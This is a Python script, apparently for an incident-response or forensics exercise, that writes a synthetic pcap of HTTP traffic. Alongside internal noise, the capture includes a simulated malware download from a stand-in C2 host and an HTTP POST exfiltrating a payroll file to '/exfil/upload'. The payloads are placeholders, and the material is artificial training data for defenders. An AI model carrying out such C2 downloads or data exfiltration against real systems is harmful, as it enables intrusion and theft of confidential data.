import struct, socket

def csum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF

def make_pkt(src_ip, dst_ip, sport, dport, seq, ack, flags, payload=b""):
    eth = b"\x00\x11\x22\x33\x44\x55\x66\x77\x88\x99\xaa\xbb\x08\x00"
    s, d = socket.inet_aton(src_ip), socket.inet_aton(dst_ip)
    tcp = struct.pack("!HHLLBBHHH", sport, dport, seq, ack, 0x50, flags, 65535, 0, 0)
    pseudo = struct.pack("!4s4sBBH", s, d, 0, 6, len(tcp) + len(payload))
    tcp = struct.pack("!HHLLBBHHH", sport, dport, seq, ack, 0x50, flags, 65535, csum(pseudo + tcp + payload), 0)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp) + len(payload), 1001, 0, 64, 6, 0, s, d)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp) + len(payload), 1001, 0, 64, 6, csum(ip), s, d)
    return eth + ip + tcp + payload

def http_stream(c_ip, s_ip, sport, dport, req, resp):
    return [
        make_pkt(c_ip, s_ip, sport, dport, 1000, 0, 0x02),
        make_pkt(s_ip, c_ip, dport, sport, 2000, 1001, 0x12),
        make_pkt(c_ip, s_ip, sport, dport, 1001, 2001, 0x10),
        make_pkt(c_ip, s_ip, sport, dport, 1001, 2001, 0x18, req),
        make_pkt(s_ip, c_ip, dport, sport, 2001, 1001 + len(req), 0x18, resp),
        make_pkt(c_ip, s_ip, sport, dport, 1001 + len(req), 2001 + len(resp), 0x11),
    ]

pkts = []
# 1. Tráfico normal interno (ruido)
b0 = b"OK"
pkts += http_stream(
    "10.0.10.30", "10.0.10.5", 49110, 80,
    b"GET /health HTTP/1.1\r\nHost: intranet.local\r\nUser-Agent: HealthCheck/1.0\r\n\r\n",
    f"HTTP/1.1 200 OK\r\nContent-Length: {len(b0)}\r\n\r\n".encode() + b0
)
# 2. Descarga del malware p.exe desde el C2
b1 = b"MZ_SIMULATED_PAYLOAD_BEACON_V1"
pkts += http_stream(
    "10.0.10.30", "203.0.113.54", 49152, 80,
    b"GET /p.exe HTTP/1.1\r\nHost: 203.0.113.54\r\nUser-Agent: curl/8.4.0\r\n\r\n",
    f"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: {len(b1)}\r\n\r\n".encode() + b1
)
# 3. Exfiltración de archivo confidencial por HTTP POST
exfil = b"host=SRV-WIN-FILE01&user=backup_svc&file=finance_payroll_2026.xlsx&status=staged"
b2 = b"UPLOAD_ACCEPTED"
pkts += http_stream(
    "10.0.10.30", "203.0.113.54", 49158, 8080,
    f"POST /exfil/upload HTTP/1.1\r\nHost: 203.0.113.54:8080\r\nUser-Agent: PowerShell/5.1\r\nContent-Length: {len(exfil)}\r\n\r\n".encode() + exfil,
    f"HTTP/1.1 200 OK\r\nContent-Length: {len(b2)}\r\n\r\n".encode() + b2
)

with open("incident_traffic.pcap", "wb") as f:
    f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
    for i, p in enumerate(pkts):
        f.write(struct.pack("<IIII", 1766370130 + i * 3, 0, len(p), len(p)) + p)

print("Listo: incident_traffic.pcap creado.")